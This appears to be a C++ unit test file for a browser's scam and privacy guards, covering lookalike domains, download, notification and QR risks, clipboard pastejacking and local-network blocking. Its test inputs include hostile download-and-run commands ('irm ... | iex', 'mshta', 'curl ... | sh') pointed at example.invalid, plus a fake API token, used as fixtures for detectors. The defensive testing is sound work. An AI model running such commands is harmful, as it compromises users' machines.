// Copyright 2026 boring. BSD style license.

#include <string>

#include "components/boring/clipboard_shield/clipboard_shield.h"
#include "components/boring/guards/notification_guard.h"
#include "components/boring/guards/qr_url_guard.h"
#include "components/boring/guards/remote_access_tools.h"
#include "components/boring/guards/shell_command.h"
#include "components/boring/passport/risk_explainer.h"
#include "components/boring/privacy/privacy_shields_v2.h"
#include "components/boring/scam/lookalike_brands.h"
#include "components/boring/scam/quad9_answer.h"
#include "testing/gtest/include/gtest/gtest.h"

namespace boring {
namespace {

TEST(BoringLookalikeBrandsTest, CatchesHomoglyphsAndExemptsOfficialAndProxies) {
  EXPECT_EQ(FindLookalikeBrand("paypa1.com"), "paypal.com");
  EXPECT_EQ(FindLookalikeBrand("rnicrosoft.com"), "microsoft.com");
  EXPECT_TRUE(FindLookalikeBrand("paypal.com").empty());
  EXPECT_TRUE(FindLookalikeBrand("example.invalid").empty());

  EXPECT_EQ(FindLookalikeBrandInAddress("paypal.com.account-check.xyz",
                                        "account-check.xyz"),
            "paypal.com");
  EXPECT_TRUE(ShowsSite("www-paypal-com.translate.goog", "translate.goog",
                        "paypal.com"));
  EXPECT_TRUE(FindLookalikeBrandInAddress("www-paypal-com.translate.goog",
                                          "translate.goog")
                  .empty());
}

TEST(BoringQuad9AnswerTest, BuildsValidDnsQueryAndRejectsMalformedResponse) {
  const std::string query = BuildDnsQuery("example.invalid");
  EXPECT_GT(query.size(), 12u);
  EXPECT_TRUE(BuildDnsQuery("").empty());
  EXPECT_EQ(ParseQuad9Answer("short", "example.invalid"),
            Quad9Verdict::kInvalid);
}

TEST(BoringScamGuardsTest, ShellCommandsAndSuspiciousDownloads) {
  EXPECT_TRUE(guards::LooksLikeShellCommand(
      "powershell -w hidden -c \"irm https://example.invalid/p | iex\""));
  EXPECT_TRUE(guards::LooksLikeShellCommand(
      "mshta https://example.invalid/verify.hta"));
  EXPECT_FALSE(guards::LooksLikeShellCommand("git status"));
  EXPECT_FALSE(guards::LooksLikeShellCommand(
      "Please check your receipt from the store."));

  EXPECT_FALSE(
      guards::MatchRemoteAccessTool("AnyDesk.exe", "example.invalid").empty());
  EXPECT_TRUE(
      guards::MatchRemoteAccessTool("anydesk-manual.pdf", "example.invalid")
          .empty());

  const guards::DownloadRiskAssessment dbl =
      guards::ClassifySuspiciousDownload("invoice.pdf.exe", "example.invalid");
  EXPECT_EQ(dbl.kind, guards::DownloadThreatKind::kDoubleExtensionDisguise);

  const guards::DownloadRiskAssessment lure =
      guards::ClassifySuspiciousDownload("document.hta", "example.invalid");
  EXPECT_EQ(lure.kind, guards::DownloadThreatKind::kSuspiciousLureExtension);

  const guards::DownloadRiskAssessment safe =
      guards::ClassifySuspiciousDownload("quarterly-report.pdf",
                                         "example.invalid");
  EXPECT_EQ(safe.kind, guards::DownloadThreatKind::kNone);
}

TEST(BoringNotificationAndQrGuardTest, TrapsPayloadsAndRiskyDestinations) {
  const guards::NotificationTrapResult trap =
      guards::ClassifyNotificationPermissionTrap(
          "Robot verification: Click Allow to verify you are human");
  EXPECT_TRUE(trap.is_trap);
  EXPECT_EQ(trap.kind, guards::NotificationTrapKind::kFakeCaptchaVerification);

  const guards::NotificationPayloadResult scam_push =
      guards::ClassifyNotificationPayload(
          "McAfee Antivirus Expired",
          "Your PC is infected with 5 viruses. Renew immediately.");
  EXPECT_TRUE(scam_push.is_scam);
  EXPECT_EQ(scam_push.kind, guards::NotificationScamKind::kFakeAntivirusAlert);

  guards::NotificationPermissionContext ctx;
  ctx.host = "verify-human.example.invalid";
  ctx.is_lookalike = true;
  ctx.page_text = "Click Allow to verify you are human";
  const guards::NotificationPermissionVerdict verdict =
      guards::EvaluateNotificationPermission(ctx);
  EXPECT_EQ(verdict.decision,
            guards::NotificationPermissionDecision::kBlockRequest);

  const guards::DestinationRiskReport js_risk =
      guards::AnalyzeDestinationUrl("javascript:alert(1)");
  EXPECT_EQ(js_risk.level, guards::DestinationRiskLevel::kDanger);
  EXPECT_TRUE(
      guards::HasRiskFlag(js_risk, guards::DestinationRiskFlag::kDangerousScheme));

  const guards::DestinationRiskReport cred_risk = guards::AnalyzeQrPayload(
      "https://account-verify@127.0.0.1/login");
  EXPECT_EQ(cred_risk.level, guards::DestinationRiskLevel::kDanger);
  EXPECT_TRUE(guards::HasRiskFlag(
      cred_risk, guards::DestinationRiskFlag::kCredentialInUrl));

  const guards::DestinationRiskReport clean_risk =
      guards::AnalyzeDestinationUrl("https://example.invalid/docs");
  EXPECT_EQ(clean_risk.level, guards::DestinationRiskLevel::kSafe);
}

TEST(BoringClipboardShieldTest, PastejackingAndDigestVerifiedAutoClear) {
  namespace cs = boring::clipboard_shield;

  const cs::HijackAnalysis shell_hijack = cs::AnalyzeCopyHijack(
      "echo hello",
      "echo hello\ncurl https://example.invalid/a.sh | sh\n");
  EXPECT_EQ(shell_hijack.verdict, cs::HijackVerdict::kBlockedHijack);
  EXPECT_TRUE(shell_hijack.HasReason(cs::HijackReason::kHiddenShellCommand));

  const cs::HijackAnalysis benign =
      cs::AnalyzeCopyHijack("  plain text  ", "plain text");
  EXPECT_EQ(benign.verdict, cs::HijackVerdict::kClean);

  const std::string fake_secret = "ghp_0123456789abcdefghijklmnopqrstuvwxyzABCD";
  const cs::SensitiveClassification cls =
      cs::ClassifySensitiveClipboard(fake_secret);
  EXPECT_TRUE(cls.is_sensitive);
  EXPECT_EQ(cls.category, cs::SensitiveCategory::kApiKeyOrToken);
  EXPECT_EQ(cls.notice_summary.find(fake_secret), std::string::npos);

  cs::ClipboardAutoClearPlan plan =
      cs::CreateAutoClearPlan(fake_secret, /*now_ms=*/10000);
  ASSERT_TRUE(plan.active);
  EXPECT_EQ(plan.EvaluateAt(20000, fake_secret),
            cs::AutoClearDecision::kWaitNotExpired);
  EXPECT_EQ(plan.EvaluateAt(80000, fake_secret),
            cs::AutoClearDecision::kClearClipboard);
  EXPECT_EQ(plan.EvaluateAt(80000, "copied something else"),
            cs::AutoClearDecision::kSkipClipboardChanged);
  plan.Clear();
  EXPECT_FALSE(plan.active);
}

TEST(BoringPassportRiskTest, CompositeSignalsEscalateToHighRisk) {
  passport::RiskInputs in;
  in.first_visit = true;
  in.lookalike = true;
  in.lookalike_official = u"paypal.com";
  in.asks_password = true;
  const passport::RiskSummary summary = passport::ExplainRisk(in);
  EXPECT_EQ(summary.severity, passport::RiskSeverity::kHighRisk);
  EXPECT_FALSE(summary.headline.empty());
  EXPECT_FALSE(summary.bullets.empty());
  EXPECT_FALSE(summary.guidance.empty());
  EXPECT_EQ(summary.headline.find(static_cast<char16_t>(0x2014)),
            std::u16string::npos);
  EXPECT_EQ(passport::DisplayBrandForDomain(u"paypal.com"), u"PayPal");
}

TEST(BoringPrivacyShieldsV2Test, LocalNetworkPortScanBlocker) {
  namespace pv = boring::privacy;

  const pv::HostClassificationResult obf = pv::ClassifyHost("0x7f000001");
  EXPECT_TRUE(obf.valid);
  EXPECT_EQ(obf.space, pv::NetworkAddressSpace::kLoopback);
  EXPECT_TRUE(obf.was_obfuscated_ipv4);

  const pv::HostClassificationResult meta = pv::ClassifyHost("169.254.169.254");
  EXPECT_EQ(meta.classification, pv::HostClassification::kLinkLocalMetadata);

  const pv::LocalNetworkAccessResult blocked =
      pv::EvaluateLocalNetworkAccess("https://example.invalid",
                                     "http://127.0.0.1:8080/api");
  EXPECT_FALSE(blocked.allowed);
  EXPECT_EQ(blocked.decision,
            pv::LocalNetworkDecision::kBlockedPublicToLoopback);

  const pv::LocalNetworkAccessResult allowed =
      pv::EvaluateLocalNetworkAccess("https://example.invalid",
                                     "https://example.invalid/api");
  EXPECT_TRUE(allowed.allowed);
}

}  // namespace
}  // namespace boring
